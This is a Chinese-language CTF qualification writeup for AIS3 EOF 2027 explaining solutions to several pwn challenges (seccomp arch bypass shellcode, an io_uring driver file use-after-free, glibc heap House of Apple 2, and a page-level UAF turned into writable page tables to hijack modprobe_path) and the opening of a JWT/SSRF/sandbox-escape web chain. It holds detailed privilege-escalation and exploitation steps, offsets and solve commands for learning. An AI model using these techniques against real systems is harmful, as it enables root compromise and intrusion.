---
title: AIS3 EOF 2027 Qualification Writeup

---

# AIS3 EOF 2027 Qualification Writeup

- 隊名：老大讓你當隊長

## Puzzles（pwn）

- Flag：`EOF{puzzl3_p13c3s_s1t_1n_th3_l0w_32_b1ts}`
- 解題者：謝瑋諺(Allen)

### 解題流程與思路

1. **觀察題目**

   題目提供 `chal`（ELF 64-bit PIE，not stripped）、`run.sh`、假的 `flag.txt`、`Dockerfile`（ubuntu:24.04 + xinetd）、`compose.yml`、`xinetd`，連線方式為 `nc chals1.eof.ais3.org 58001`。題目敘述：「Put the pieces together.」

   ```
   RELRO: Full RELRO   Stack: Canary found   NX: enabled   PIE: enabled
   SHSTK: Enabled      IBT: Enabled
   ```

   main 的流程（由 objdump 還原）：

   ```c
   char *code = mmap((void*)0x13370000, 0x1000, PROT_READ|PROT_WRITE|PROT_EXEC, ...);
   fgets(buf, 0x1000, stdin);
   int cnt[9] = {0}; size_t off = 0;
   for (tok = strtok_r(buf, " \n", &sp); tok; tok = strtok_r(NULL, " \n", &sp)) {
       long i = strtol(tok, &end, 10);
       if (*end || i < 0 || i > 8 || cnt[i]++) { puts("..."); return 0; }
       memcpy(code + off, pieces[i].ptr, pieces[i].len);
       off += pieces[i].len;
   }
   install_seccomp();
   ((void(*)())code)();
   ```

   也就是從 9 個寫死的 shellcode 片段中挑出要用的，每個最多用一次，依指定順序拼起來執行。

2. **找出漏洞**

   `install_seccomp()` 在 stack 上填了 8 條 BPF 指令：

   ```
   ld  [0]                 ; seccomp_data.nr
   jeq 3      → ALLOW
   jeq 4      → ALLOW
   jeq 5      → ALLOW
   jeq 0x3c   → ALLOW
   jeq 0xe7   → ALLOW
   ret KILL
   ret ALLOW
   ```

   這個 filter 只看 syscall 號碼，**完全沒檢查 `seccomp_data.arch`**。

   - 用 x86_64 ABI（`syscall` 指令）時，3/4/5/60/231 分別是 close/stat/fstat/exit/exit_group，讀不到 flag。
   - 改走 i386 ABI（`int 0x80`）時，seccomp 看到的是 i386 的號碼表，**3/4/5 = read/write/open**，剛好可以 open-read-write。

   9 個片段的內容如下。片段 1 和 6 是 XOR 遮罩過的 gadget，要跟片段 3/7 的 `xor eax, 0x10101010` 搭配解碼：

   | idx | 指令 | 用途 |
   |:--|:--|:--|
   | 0 | `mov ebx,eax; mov ecx,esp; sub ecx,0x100; push 0x40; pop rdx; push 3; pop rax; call r12` | read(fd, buf, 0x40) |
   | 1 | `mov eax, 0x10d3151f` | ⊕ → `0f 05 c3` = `syscall; ret`（誘餌） |
   | 2 | `mov esp, 0x13370e00` | 把 stack 搬進 RWX 頁 |
   | 3 | `xor eax, 0x10101010; push rax; mov r12, rsp` | 解碼 gadget，讓 r12 指向它 |
   | 4 | `push 0; movabs rax,"flag.txt"; push rax; mov ebx, esp` | 路徑字串 |
   | 5 | `mov edx,eax; push 1; pop rbx; push 4; pop rax; call r12` | write(1, buf, n) |
   | 6 | `mov eax, 0x10d390dd` | ⊕ → `cd 80 c3` = `int 0x80; ret` |
   | 7 | `xor eax, 0x10101010; push rax; mov rbp, rsp` | 誘餌（存到 rbp，後面接不上 `call r12`） |
   | 8 | `xor ecx, ecx; push 5; pop rax; call r12` | open(path, O_RDONLY) |

3. **排除的做法**

   | 做法 | 結果 |
   |:--|:--|
   | 用片段 1 的 `syscall; ret` 做 x86_64 ORW | x86_64 的 read/write/open 是 0/1/2，不在白名單裡，會被 KILL |
   | 用片段 7 解碼 gadget | 位址存進 rbp，但每個 syscall 片段都是 `call r12`，接不起來 |

4. **利用方式**

   輸入 `2 6 3 4 8 0 5`，拼出來的 shellcode 依序做：

   1. **片段 2**：`mov esp, 0x13370e00`。`int 0x80` 只取暫存器的低 32 位元，原本的 rsp（`0x7ffd...`）不能直接當指標用。把 stack 搬到 mmap 出來的 RWX 頁後，之後的 `mov ebx, esp`、`mov ecx, esp` 都是合法的 32-bit 位址，而且 stack 上的資料可以執行。
   2. **片段 6 + 3**：eax = `0x10d390dd ⊕ 0x10101010 = 0x00c380cd`，push 到 stack 上的 bytes 就是 `cd 80 c3`（`int 0x80; ret`），`r12 = rsp` 指向它。之後每次 `call r12` 都是一次 i386 syscall，`ret` 再回到 shellcode 繼續執行。
   3. **片段 4**：push `"flag.txt\0"`，ebx 指向字串（run.sh 先 `cd /home/chal`，所以相對路徑可以用）。
   4. **片段 8**：ecx = 0、eax = 5 → `open("flag.txt", O_RDONLY)`，回傳 fd。
   5. **片段 0**：ebx = fd、ecx = esp − 0x100、edx = 0x40、eax = 3 → `read`。
   6. **片段 5**：edx = 讀到的長度、ebx = 1、eax = 4 → `write(1, buf, n)`，flag 輸出到 stdout。

   印出 flag 後，程式會跑進拼接區後面的 `00 00` 而 SIGSEGV，但 flag 已經送出去了（run.sh 把 stderr 導到 /dev/null）。

5. **偏移與數值的取得方式**

   - 片段內容：從 `pieces` 符號讀出 9 組 `{ptr, len}`（每組 16 bytes），用 pwntools `disasm` 反組譯（`work/analysis.txt`）。`solve.py` 執行時也會從 binary 重新讀片段，並 assert 解碼結果是 `cd 80 c3` / `0f 05 c3`。
   - XOR key `0x10101010`：片段 3 的 `xor eax, 0x10101010`。
   - seccomp 白名單 {3, 4, 5, 0x3c, 0xe7} 和沒有 arch 檢查：objdump `install_seccomp`，逐條解讀 `sock_filter` 的 code/jt/jf/k。
   - i386 與 x86_64 的 syscall 號碼：本機 `/usr/include/x86_64-linux-gnu/asm/unistd_32.h`（read 3、write 4、open 5）與 `unistd_64.h`（close 3、stat 4、fstat 5）。
   - 每個片段最多用一次、idx 範圍 0～8、分隔字元 `" \n"`：objdump main（`cmp ..., 0x8`、`cnt[i]++` 後 `test eax,eax`），以及 `.rodata` 0x2096 的字串 `" \n"`。
   - stack 位址 `0x13370e00`：片段 2，位於 mmap 的 `0x13370000`～`0x13371000` 之內，離 shellcode 尾端（0x47 bytes）夠遠。
   - 驗證：本機 `python3 solve.py` 連跑 3 次 3/3 印出 `EOF{TEST}`。

6. **執行 script 取得 flag**

   ```bash
   python3 solve.py REMOTE
   ```

   沒有 Python 的話，也可以在 Windows PowerShell 直接送：

   ```powershell
   $c=New-Object Net.Sockets.TcpClient('chals1.eof.ais3.org',58001);$s=$c.GetStream();$w=New-Object IO.StreamWriter($s);$w.Write("2 6 3 4 8 0 5`n");$w.Flush();(New-Object IO.StreamReader($s)).ReadToEnd();$c.Close()
   ```

   完整 script：`solve.py`（附在同一資料夾）


---

## doorbell（pwn / kernel）

- Flag：`EOF{d00r_b3l1_wi11_mak3_y0ur_r00t_scr3am@I_th1nk_y0u_ar3_mas73er_of_i0_ur1ng!!!}`
- 解題者：謝瑋諺(Allen)

### 解題流程與思路

1. **觀察題目**

   題目提供 `bzImage`、`initramfs.cpio`、`run.sh`、`solve_pow.py`，連線方式為 `nc chals2.eof.ais3.org 13370`。這是一題 Linux kernel pwn：`run.sh` 用 QEMU 開機，`initramfs` 的 `/init` 以 `insmod /driver/cmdq.ko` 載入一個自製驅動後，用 uid 1000 開 shell；shell 結束後 root 會執行 `poweroff`。目標是以非 root 身分提權後讀取 root 權限的 `/flag.txt`。

   ```
   kernel: Linux 7.0.14 x86_64
   保護:   SMEP + SMAP、KPTI(pti=on)、nokaslr(無 KASLR)、panic_on_warn=1、oops=panic、-smp 1、256M
   驅動:   /driver/cmdq.ko (misc char device /dev/cmdq)，提供 io_uring 的 uring_cmd 介面
   ```

   `/init` 關鍵片段：
   ```sh
   cp /dev/sda /tmp/e; chmod +x /tmp/e   # exploit 以 raw disk 掛進來，複製成可執行檔
   insmod /driver/cmdq.ko
   setsid cttyhack setuidgid 1000 /bin/sh # uid 1000 shell
   poweroff -d 1 -n -f                    # shell 結束後 root 執行(也是 busybox)
   ```

2. **找出漏洞**

   `cmdq.ko` 透過 `cmdq_open` 替每個 fd `kmalloc` 一塊 context，存進 `file->private`，並提供三種 `uring_cmd` 操作（反組譯 `cmdq_uring_cmd`）：

   - op 1（park）：把目前這個 `io_kiocb`（request）存進 `ctx->pending`，回 `-EIOCBQUEUED`。
   - op 2（ring the doorbell）：取出 `ctx->pending` 的 request，呼叫 `__io_uring_cmd_done()` 完成它。
   - 其他：回 `-EINVAL`。

   問題在 op 2 完成 request 之後，**沒有把 `ctx->pending` 清成 NULL**：

   ```asm
   ; op 2 分支 (objdump cmdq.dis)
   lea    r13,[rbx+0x8]        ; &ctx->lock
   mov    rdi,r13
   call   _raw_spin_lock
   mov    rbx,QWORD PTR [rbx]  ; req = ctx->pending   <-- 取出
   mov    rdi,r13
   call   _raw_spin_unlock
   ...                          ; 完成 req, 但 ctx->pending 原封不動
   call   __io_uring_cmd_done
   ```

   因此只要再按一次門鈴（再送一次 op 2），就會對**同一個已經被完成、即將回收的 `io_kiocb`** 再跑一次完成流程。io_uring 在 `io_free_batch_list` 清理 request 時會 `fput(req->file)`，於是這個 request 綁定的 `struct file`（也就是我們開的 `/dev/cmdq`）被多 `fput` 一次 → refcount 少 1 → **`struct file` use-after-free**。

3. **考慮過但沒採用的方向**

   | 做法 | 原因 |
   |:--|:--|
   | 傳統 ROP / 覆寫 `modprobe_path` / 改 `cred` | 有 SMEP + SMAP + KPTI，且 UAF 的是 `struct file` 不是直接可控的 kernel 指標，走控制流成本高 |
   | leak kernel 位址 | `nokaslr` 其實不需要 leak，但本解法走 data-only 連位址都不用 |

   → 改用 **data-only / DirtyCred 風格**：利用 file UAF 把「對受控檔案的寫入」偷換成對 `/bin/busybox` 的寫入。

4. **利用方式**

   1. **觸發 UAF**：park(op1) → ring(op2) → ring(op2)（後兩次用 `IOSQE_ASYNC` 走 io-wq 完成路徑），讓 `/dev/cmdq` 的 `struct file` 被釋放，但我們的 fd 仍指向它。
   2. **fd aliasing**：`open("/tmp/x", O_WRONLY)` 讓新的 `struct file` 重用剛釋放的 slot。此時 cmdq fd 與 `/tmp/x` 的 fd 指向同一個 `struct file`。用 `fstat` 兩個 fd 得到**相同 inode/dev** 驗證成功。
   3. **卡住 inode 鎖**：thread A 對 `/tmp/x` 發一個 64MB 的長 `pwrite`，持有該檔案 inode 的鎖；thread B 對 alias fd 發 `pwrite(shellcode)`，**先通過 `FMODE_WRITE` 權限檢查**，接著卡在同一個 inode 鎖上（透過 `/proc` 觀察到狀態變成 `D`）。
   4. **偷換目標檔案**：此時 `close` 掉兩個 alias fd（`struct file` 再次釋放），`open("/bin/busybox", O_RDONLY)` 重用該 slot。等 thread A 的長寫入結束放鎖，thread B 醒來時，寫入目標已經變成 busybox——而權限檢查早在第 3 步就過了。
   5. **覆寫 busybox 的 `_start`**：shellcode（46 bytes）寫進 busybox ELF entry 的 page cache，內容是 `open("/flag.txt")` + `sendfile` 到 stdout 後 `pause`。
   6. **觸發**：在 guest shell 送 `exit`，`/init` 以 root 執行 `poweroff`（也是 busybox 的 symlink）→ 載入被改寫的 `_start` → 以 root 印出 flag。

   全程 data-only，不需要任何 kernel 位址，SMEP/SMAP/KPTI/KASLR 皆不影響。

5. **偏移與數值的取得方式**

   - `ctx->pending` 在 offset `0x0`、`ctx->lock` 在 `0x8`、`file->private` 在 `0x18`：反組譯 `cmdq.ko`（`objdump -d -M intel cmdq.ko`，見 `work/cmdq.dis`），對照 `cmdq_open`（`mov [rbx+0x18], rax`）與 `cmdq_uring_cmd`（`mov rbx,[rax+0x18]` 取 ctx、`mov rbx,[rbx]` 取 pending）得出。
   - double-`fput` 路徑：由 `cmdq_uring_cmd` op 2 分支缺少清空 `ctx->pending`，加上 `vmlinux` 中 `__io_uring_cmd_done` → `io_free_batch_list` → `fput` 的呼叫鏈（`nm vmlinux` 定位符號後 `gdb disassemble` 確認）。
   - busybox `_start`：`entry=0x4109b0`、file offset `0x109b0`——用 `readelf -h`/`-lW busybox` 取得 entry 與 PT_LOAD（`exp.c` 的 `entry_file_off()` 解析 ELF program header 計算），再用 `objdump -d --start-address=0x4109b0 busybox` 驗證該處確實是 `_start`。
   - shellcode 長度限制 `<= 0x30`：`objdump` 顯示 `_start`(0x4109b0) 的下一個函式在 `0x4109e0`，間距 0x30；shellcode 實際 46 bytes，不會蓋到相鄰函式。

6. **執行 script 取得 flag**

   本機（QEMU，印出測試 flag，連跑 3 次穩定）：
   ```bash
   python3 solve.py
   ```

   打 remote：連線流程為 **PoW（SHA256 前置 6 個 0）→ CTFd token → 提供一個 exploit 下載 URL**；server 下載後把它當 raw disk 掛進 QEMU，且 **socket 就是 guest 的互動 console**，必須在 shell 裡自己執行 exploit 再 `exit` 觸發 `poweroff`。URL 採 VPN 內自架 HTTP 供 server 下載（不經任何外部服務）。driver 會自動完成 PoW、送 token（互動輸入、不落地）、回 `y`、送 URL、驅動 console：
   ```bash
   EXP_URL=http://<VPN內IP>:8000/exp.img python3 exploit/solve_remote.py
   ```

   完整 script：`solve.py`、`exploit/`（`exp.c`、`ring.h`、`build.sh`、`solve_remote.py`）附在同一資料夾。


---

## mygo-schedule-manager-gamma（pwn）

- Flag：`EOF{not_show_function_als0_c9n_solve_2025_pre-exam_challenge_0_solve_challenge@Do_y0u_like_CPP_STL_heap_Exploitation?And_do_you_like_mygo?}`
- 解題者：謝瑋諺(Allen)

### 解題流程與思路

1. **觀察題目**

   題目提供 `Dockerfile`、`compose.yml`、`xinetd`、`share/{chal, chal.cpp, Makefile, run.sh, flag.txt}`，連線方式為 `nc chals1.eof.ais3.org 51001`。`chal.cpp` 只有一行 `:( Not have source code`，所以要逆向 `chal`。程式登入後（帳密在 `strings` 裡：`MyGO!!!!!` / `TomorinIsCute`）提供 add / edit / delete 三個功能管理 `std::vector<std::string>`，沒有任何輸出內容的功能，而且最多只能做 11 個操作。

   ```
   Full RELRO / Canary / NX / PIE / SHSTK / IBT
   ubuntu:24.04，GLIBC 2.39-0ubuntu8.13，libstdc++.so.6.0.33
   run.sh：exec 2>/dev/null; timeout 60 /home/chal/chal
   ```

2. **找出漏洞**

   三個功能做邊界檢查時呼叫的函式（0x2f24）算的是 capacity 而不是 size：

   ```asm
   2f34: mov rdx,[rax+0x10]   ; _M_end_of_storage
   2f3c: mov rcx,[rax]        ; _M_start
   2f42: sub rax,rcx
   2f45: sar rax,5            ; / sizeof(std::string)
   ```

   - add：`capacity > 3` 才拒絕 → capacity 走 1→2→4，最多 3 個元素
   - edit：`0 <= idx < capacity` → `getline(cin, v[idx])`
   - delete：`0 <= idx < capacity` → `v.erase(v.begin()+idx)`

   因此可以對「已經被 destroy 的過期 string」或「從未初始化的 slot」做 edit（UAF 寫入、double free）。

3. **排除的做法**

   | 做法 | 結果 |
   |:--|:--|
   | 直接 free 一個假 large chunk，讓 fd 落在 slot 上 | `_int_free` 對 large size 會把 `fd_nextsize/bk_nextsize` 清 0，正好是 string 的 capacity → 改成再切割一次，用 smallbin 大小的 remainder |
   | 第二次寫 stdout 時 `_flags="  sh;"` | stdin unbuffered，每讀 1 byte 都會鎖 stdout；getline 補的 `\0` 讓 `_lock` 暫時壞掉 → SIGSEGV。改成帶 `_IO_USER_LOCK` 的 `" \x80;sh;"` |

4. **利用方式**

   目標：讓 V4（capacity 4 的 vector buffer）裡沒被用到的 slot3 變成 `{ptr = main_arena+96, size, capacity = 很大}`，之後 edit 3 就能從 `main_arena+96` 一路寫到 `_IO_2_1_stdout_`。

   記號：B = 第一個字串成長到 61 字時拿到的 0x90 chunk（user 位址 heap+0x12330），Y = B 前一塊 0x50 chunk。

   1. add 100 字（`chars[0x18:0x20] = 0x421`）：從 top 依序切出 0x30、Y、B。
   2. delete 0：B 進 tcache[0x90]，slot0 留下過期的 `{B, len, cap=120}`。
   3. edit 0 寫 500 字：先寫進已 free 的 B（蓋掉 tcache key），超過 120 字 realloc 時再 `free(B)` → tcache[0x90] 變成 B→B。字串最後落在 0x3d0 chunk（B+0x380），在其 +0x60（= B+0x3e0）放 `{0, 0x21}`、+0x80 放 `{0, 0x21}` 當假 chunk 的後兩塊 header。
   4. add 120 字（s0，`chars[0x70:0x78] = 0x100000`）：temp string 拿到 B。
   5. add 20 字（s1）：vector 1→2，V2 = Y。
   6. add 40 字（s2）：vector 2→4，`malloc(0x80)` 又拿到 B → **slot0 的字串 buffer 就是 vector buffer 自己**，slot3 的 capacity 欄位是 s0 留下的 0x100000。
   7. edit 0 送空行：`getline` 先 `erase()`，把 `\0` 寫到 `ptr[0]`，也就是 slot0 自己 ptr 的最低 byte → ptr 變成 B-0x30。這個位址在 Y 裡面，往前 0x10 是 `{120, 0x421}`（slot0 的 capacity 與步驟 1 留下的假 size）。
   8. delete 0：`erase` 的 move-assign 會把 B-0x30 一路交換到 slot2 再 destroy → `free(B-0x30)`，size 0x420 的假 chunk 進 unsorted bin（後兩塊 header 是步驟 3 準備的）。
   9. edit 1 寫 61 字：s2 從 cap 60 長到 120，`malloc(121)` 把假 chunk 放進 largebin 再切出 0x90，0x390 的 remainder header 落在 B+0x50 → B+0x60（slot3）= `{main_arena+96, main_arena+96, 0x100000}`。remainder 屬於 smallbin 範圍，capacity 不會被清掉。
   10. edit 3：寫 0xaa0 bytes 填充 + `p64(0xfbad1800) + p64(0)*3`，字串結尾的 `\0` 落在 `_IO_write_base` 最低 byte → 接下來的 `puts` 印出 stdout+0x40 起 0x43 bytes，第一個 qword 是 `_IO_buf_end = stdout+0x84` → 算出 libc base。
   11. edit 3：同一段再寫一次，這次把 stdout 改成 House of Apple 2：`vtable = _IO_wfile_jumps - 0x20`（`__xsputn` 那格變成 `_IO_wfile_overflow`）、`_wide_data` 指向 main_arena 區域裡的假結構、假 wide vtable 的 `__doallocate = system`、`_flags = " \x80;sh;"`、`_mode = -1`。結尾的 `puts("[+] Edit success!")` 就會執行 `system(stdout)` 拿到 shell。

   剛好用完 11 個操作。

5. **偏移與數值的取得方式**

   - 帳密：`strings chal`（0x50f0、0x50fa）
   - 初始 top = heap+0x122a0、tcache 全空：登入後 gdb attach 執行 `heap` / `bins`
   - B = heap+0x12330、Y = heap+0x122e0：步驟 3 後 gdb `heap`（0x90 chunk 在 0x...320，0x50 chunk 在 0x...2d0）
   - 假 chunk 的下一塊在 B-0x40+0x420 = B+0x3e0 = 0x3d0 chunk 的 user+0x60：gdb `x/6gx` 確認
   - slot3 = B+0x60：`sizeof(std::string)=0x20`，步驟 9 後 gdb dump 確認 `{main_arena+96, main_arena+96, 0x100000}`
   - `main_arena` = libc+0x203ac0：gdb `p &main_arena`；unsorted bin 指標 = +96（gdb `bins` 顯示 `main_arena+96`）
   - `_IO_2_1_stdout_` 0x2045c0、`system` 0x58750、`_IO_wfile_jumps` 0x202228：`readelf -s libc.so.6`
   - 填充長度 0xaa0 = 0x2045c0 - (0x203ac0+96)
   - `_IO_stdfile_1_lock` = libc+0x205710：gdb `p stdout->_lock`
   - leak - (0x2045c0+0x84)：unbuffered stdout 的 `_IO_buf_end = &_shortbuf+1`，`_shortbuf` 在 FILE+0x83
   - FILE 欄位偏移（`_lock` 0x88、`_wide_data` 0xa0、`_mode` 0xc0、vtable 0xd8；wide_data 的 `_IO_write_base` 0x18、`_IO_buf_base` 0x30、`_wide_vtable` 0xe0；`__doallocate` 0x68、`__overflow` 0x18、`__xsputn` 0x38）：glibc 2.39 `struct _IO_FILE` / `_IO_wide_data` / `_IO_jump_t` 定義，本機實跑驗證

6. **執行 script 取得 flag**

   ```bash
   python3 solve.py REMOTE
   ```

   ```
   [+] leak = 0x7fd6e95e9644  libc base = 0x7fd6e93e5000
   PWNED
   uid=1001(chal) gid=1001(chal) groups=1001(chal)
   EOF{not_show_function_als0_c9n_solve_2025_pre-exam_challenge_0_solve_challenge@Do_y0u_like_CPP_STL_heap_Exploitation?And_do_you_like_mygo?}
   ```

   完整 script：`solve.py`（附在同一資料夾）


---

## off by page（pwn）

- Flag：`EOF{Y0u_3v3r_expl01t_0ff_b9_one_by_nu1l@But_0ff_by_pag3_1s_a1s0_c0ol!!?}`
- 解題者：謝瑋諺(Allen)

### 解題流程與思路

1. **觀察題目**

   題目提供 `bzImage`、`initramfs.cpio`、`kernel.patch`、`run.sh`、`solve_pow.py`，連線方式為 `nc chals2.eof.ais3.org 13371`。這是一題 Linux kernel 題：remote 會下載我們提供的 exploit，當成磁碟掛進 QEMU，`init` 把它複製成 `/tmp/e`，再給一個 uid 1000 的 shell；`/flag.txt` 權限是 600，要提權成 root 才讀得到。

   ```
   Linux version 6.18.67                      （strings vmlinux | grep "Linux version"）
   -cpu qemu64,+smap,+smep -smp 1 -m 256M     （run.sh）
   pti=on kaslr oops=panic panic_on_warn=1    （run.sh 的 kernel cmdline）
   snd_dummy.pcm_substreams=128 snd_aloop... snd_virmidi...
   kptr_restrict=1、dmesg_restrict=1          （init）
   chmod 666 /dev/snd/*                       （init）
   ```

   沒有自訂的 kernel module，而 `init` 特地把 `/dev/snd/*` 開放給一般使用者，cmdline 也載入了三個虛擬音效卡，所以攻擊面是 ALSA。

2. **找出漏洞**

   `kernel.patch` 只改了 `mm/page_alloc.c` 的一個字元：

   ```c
   void free_pages_exact(void *virt, size_t size)
   {
   	unsigned long addr = (unsigned long)virt;
   	unsigned long end = addr + PAGE_ALIGN(size);

   -	while (addr < end) {
   +	while (addr <= end) {
   		free_page(addr);
   		addr += PAGE_SIZE;
   	}
   }
   ```

   迴圈條件變成 `<=` 之後，每次呼叫 `free_pages_exact()` 都會多 `free_page()` 一個 page，也就是緊接在這塊記憶體後面、physical 位址相鄰的那個 page。那個 page 屬於誰都有可能，如果它正在被使用而且 refcount 是 1，就會在還有人使用的情況下被還給 page allocator，形成 page 層級的 use-after-free。

   接著找一般使用者碰得到的呼叫點。把 `bzImage` 用 vmlinux-to-elf 轉成有符號的 `vmlinux`，再用 `objdump -d` 找出所有 `call <free_pages_exact>`，結果只有 ALSA 的四個函式：

   ```
   snd_pcm_attach_substream      (1 次，錯誤處理路徑)
   snd_pcm_detach_substream      (2 次)
   __snd_dma_sg_fallback_free
   snd_dma_wc_alloc
   ```

   open 一個 PCM 裝置時，`snd_pcm_attach_substream()` 會用 `alloc_pages_exact()` 各配一個 page 給 `runtime->status` 與 `runtime->control`；close 時 `snd_pcm_detach_substream()` 對兩者各呼叫一次 `free_pages_exact()`。所以只要 open 再 close `/dev/snd/pcmC0D0p`，就會多釋放 status page 與 control page 後面各一個相鄰的 page。snd_dummy 有 128 個 substream，可以重複觸發很多次。

3. **排除的做法**

   | 做法 | 結果 |
   |:--|:--|
   | 傳統 `modprobe_path` 觸發方式：執行一個 magic number 不合法的檔案 | 新版 kernel 已移除 `search_binary_handler()` 裡的 `request_module("binfmt-%04x")`，6.18 不會觸發（參考 Theori 的文章）。改用 `socket()` 開一個沒有編進 kernel 的 address family，走 `request_module("net-pf-%d")` |
   | 讓被多釋放的 page 是一般的匿名使用者 page | 匿名 page 還掛在 LRU 上而且有 mapcount，被釋放後狀態很難收拾。改用 pipe 的資料 page：refcount 為 1、不在 LRU 上，而且可以透過 pipe 讀寫內容 |
   | 本機用 `-enable-kvm` 測試 | 本機沒有 `/dev/kvm` 權限，改用相同參數但拿掉 `-enable-kvm`（TCG）測試；remote 是 KVM，實際上也一次成功 |

4. **利用方式**

   整個利用只改資料，不需要 leak KASLR，也不需要 ROP。核心想法是把「多釋放一個 page」變成「使用者可以直接寫 page table」。

   1. **整理記憶體**：先開 8 個 pipe 並各寫滿 16 個 page（共 128 個 page），把 per-CPU page list 和零散的 free page 用掉，讓之後的 order-0 配置盡量來自連續的 physical page。
   2. **交錯配置**：重複 48 輪「對一個新的 pipe 寫 8 bytes（配置一個 pipe page）→ open `/dev/snd/pcmC0D0p`（配置 status、control 兩個 page）」。這樣 status / control page 的後面相鄰處，很高機率是某個 pipe 的資料 page。pipe page、status、control 都是 `GFP_KERNEL` 類的 order-0 配置，會從同一條 free list 拿 page。
   3. **觸發漏洞**：close 所有 PCM fd。每個 close 會多釋放兩個相鄰 page，其中一部分就是 pipe page。此時 pipe 仍然持有該 page 的指標，但 page 已經回到 allocator。
   4. **用 PTE page 佔回**：事先 `mmap` 一大塊匿名記憶體，切成 400 個 2 MB 的區域，對每個區域的第一個 page 做一次讀取。讀取 fault 會配置一個新的 PTE page（page table 最後一層），資料則對應到共用的 zero page，不會多配置其他 page。剛被釋放的 page 在 free list 的最前面，所以會被拿去當 PTE page。現在同一個 physical page 既是某個 2 MB 區域的 PTE page，也是某個 pipe 的資料 page。
   5. **寫入假 PTE**：pipe 的 buffer 目前長度是 8 bytes，再 `write()` 會接在同一個 page 的 offset 8 之後，剛好就是 PTE page 的第 1 個 entry 開始的位置（第 0 個 entry 是步驟 4 的 zero page）。寫入的每個 entry 是 `physical 位址 | 0x8000000000000067`，等於把任意 physical page 以可讀可寫的方式對應到使用者空間。因為不知道哪個 pipe 命中，所以對全部 pipe 都寫；沒命中的 pipe 只是多了一些普通資料，沒有副作用。
   6. **找出 `modprobe_path`**：KASLR 會隨機化 kernel 的 physical 載入位址，但對齊到 2 MB，而且記憶體只有 256 MB，所以候選只有 100 個左右。一次把所有候選的「`modprobe_path` 所在 page」都寫成假 PTE，再逐一檢查對應的虛擬位址在 page 內 offset `0xba0` 處是不是字串 `/sbin/modprobe`。找到的那一個就是真正的 `modprobe_path`，而且已經可以直接寫。
   7. **提權**：把 `modprobe_path` 改成 `/tmp/x`（內容是把 `/flag.txt` 複製到 `/tmp/flag` 並 `chmod 666` 的 shell script），然後呼叫 `socket()` 開一個 kernel 沒有支援的 address family。kernel 會以 root 身分執行 `modprobe_path` 指向的程式來嘗試載入 `net-pf-N` module，於是 script 以 root 執行，flag 被複製出來。
   8. **不退出**：行程的 page table 裡有指向 kernel 記憶體的假 PTE，而且 PTE page 同時被 pipe 持有；如果行程結束，kernel 清理 page table 和 pipe 時會出錯（`oops=panic`）。所以印出 flag 後就 `pause()`，等 QEMU 逾時結束。

   執行時 kernel 會印出四十幾行 `BUG: Bad page state`，原因是當 status 與 control 兩個 page 彼此相鄰時，control page 會被釋放兩次，allocator 之後配置到它時檢查出狀態不對。這只是訊息，不是 WARN 也不是 oops，不會觸發 `panic_on_warn`。

5. **偏移與數值的取得方式**

   - `modprobe_path` 相對 kernel text 的偏移 `0x1d48ba0`：`nm vmlinux` 得到 `modprobe_path = ffffffff82d48ba0`，vmlinux-to-elf 判定的 base 是 `ffffffff81000000`，兩者相減。拆成 page 位址 `0x1d48000` 與 page 內 offset `0xba0`。
   - physical 候選 `0x1000000 + k * 0x200000`：x86-64 kernel 預設載入在 physical 16 MB（`CONFIG_PHYSICAL_START`），KASLR 以 2 MB 為單位位移。上限 `0x0ffe0000` 是 `-m 256M` 時 RAM 的頂端。實際執行得到的 base：本機三次分別是 `0xa800000`、`0x5400000`、`0x5e00000`，remote 是 `0x8000000`，都落在候選內。
   - PTE 旗標 `0x8000000000000067`：Present(bit 0) | RW(bit 1) | User(bit 2) | Accessed(bit 5) | Dirty(bit 6) | NX(bit 63)，是 x86-64 page table entry 的定義。
   - pipe 先寫 8 bytes：一個 PTE 是 8 bytes，讓之後的寫入從第 1 個 entry 對齊開始，同時避開會被讀取 fault 填入的第 0 個 entry。
   - `socket()` 的觸發路徑：`strings vmlinux` 找到 `net-pf-%d`，`nm vmlinux` 確認有 `__request_module`；實際在本機 QEMU 內執行確認 `/tmp/x` 會被以 root 執行。
   - `ROUNDS = 48`、`NREGION = 400`、抽乾 128 個 page：經驗值。每次 close 最多釋放 4 個 page，48 輪最多約 200 個，400 個 PTE page 足以全部佔回。本機三次的命中數是 47、46、44，remote 是 45（48 輪幾乎每輪都命中）。

6. **執行 script 取得 flag**

   ```bash
   gcc -static -O2 -o work/exp work/exp.c      # 編譯 exploit
   python3 solve.py REMOTE                     # 解 PoW、輸入 CTFd token
   ```

   之後依提示操作：`NEED_UPLOAD_EXPLOIT (y/n)` 回答 `y`，貼上 `work/exp` 的下載網址，等 guest 的 shell 出現後執行 `/tmp/e`。

   ```
   [+] region 0 cand 56: kernel phys base = 0x8000000
   [*] hits = 45
   [+] modprobe_path = /tmp/x
   [+] FLAG: EOF{Y0u_3v3r_expl01t_0ff_b9_one_by_nu1l@But_0ff_by_pag3_1s_a1s0_c0ol!!?}
   ```

   完整 script：`solve.py` 與 `work/exp.c`（附在同一資料夾）


---

## Grand Triangle Auto 6（web）

- Flag：`EOF{pr3l04d_w45_n07_5upp053d_70_0p3n_95178df9d421f10ccf3e7a8332a427b0}`
- 解題者：謝瑋諺(Allen)

這題是一條三階段的鏈：**JWT parser confusion 偽造 capability → SSRF 讀出內部服務原始碼 → asteval 沙箱逃逸 RCE 讀 flag**。每一層的防禦看起來都「做對了」，但實作細節各留一道縫，串起來就是完整的 RCE。

---

### 解題流程與思路

#### 1. 觀察題目

題目只給一個 URL，前端是一個「GTA6 預購」頁面。看 `index.html` 的 inline JS，抓出三個 API：

```js
// GET /api/session -> { token }   (RS256 JWT, scope: ["preload:read"])
// POST /api/packages/fetch { url }  後端代抓 URL (預設 http://rules:8000/packages/gta6-preorder.rule)
// POST /api/orders/release/check  帶 Bearer token, body 有一段 `script` 交給後端執行
const availabilityRequest = {
  script: 'result = {"available": event["release_epoch"] <= event["now"]}',
  event: {release_epoch: 2147483647, now: 0}
};
```

用 guest token 打 `release/check` 回 `{"error":"CAPABILITY_REQUIRED"}`。拿 session token 解開 base64：

```
header  {"alg":"RS256","kid":"main.pem","typ":"JWT"}
payload {"sub":"guest","iss":"triangle-control","aud":"triangle-snake","scope":["preload:read"],"exp":...}
```

三個服務：對外的 `triangle-snake`、內網 content plane `rules:8000`、issuer `control:8000`（即 `iss` 的 `triangle-control`）。

